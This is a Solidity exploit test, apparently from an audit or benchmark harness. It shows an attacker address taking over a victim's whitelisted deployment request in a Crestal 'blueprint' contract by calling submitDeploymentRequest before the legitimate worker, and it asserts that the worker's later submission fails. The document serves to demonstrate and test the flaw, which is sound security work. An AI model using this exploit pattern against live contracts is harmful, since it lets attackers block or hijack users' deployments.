// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_213_L03_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xBAD);
    address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    uint256 constant PK1 = 0xA11CE;
    uint256 constant PK2 = 0xB0B;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(vm.addr(PK1));
        _victim(vm.addr(PK2));
        _protocol(address(blueprint));

        _setup();

        bytes32 pid1 = keccak256("pid1");
        bytes32 rid1 = _createWhitelistedRequest(PK1, pid1, 1);

        vm.startPrank(worker);
        bool okBefore = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, rid1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate worker submit failed before attack");

        bytes32 pid2 = keccak256("pid2");
        bytes32 rid2 = _createWhitelistedRequest(PK2, pid2, 2);

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, rid2);

        vm.startPrank(worker);
        bool okAfter = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, rid2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "worker submit still succeeded after attacker hijack");
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(vm.addr(PK1), 1);
        nft.mint(vm.addr(PK2), 2);
        blueprint.addWhitelistAddress(vm.addr(PK1));
        blueprint.addWhitelistAddress(vm.addr(PK2));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createWhitelistedRequest(uint256 pk, bytes32 pid, uint256 tokenId) private returns (bytes32) {
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        return blueprint.createAgentWithWhitelistUsersWithSig(pid, proposal, address(0), url, tokenId, sig);
    }
}
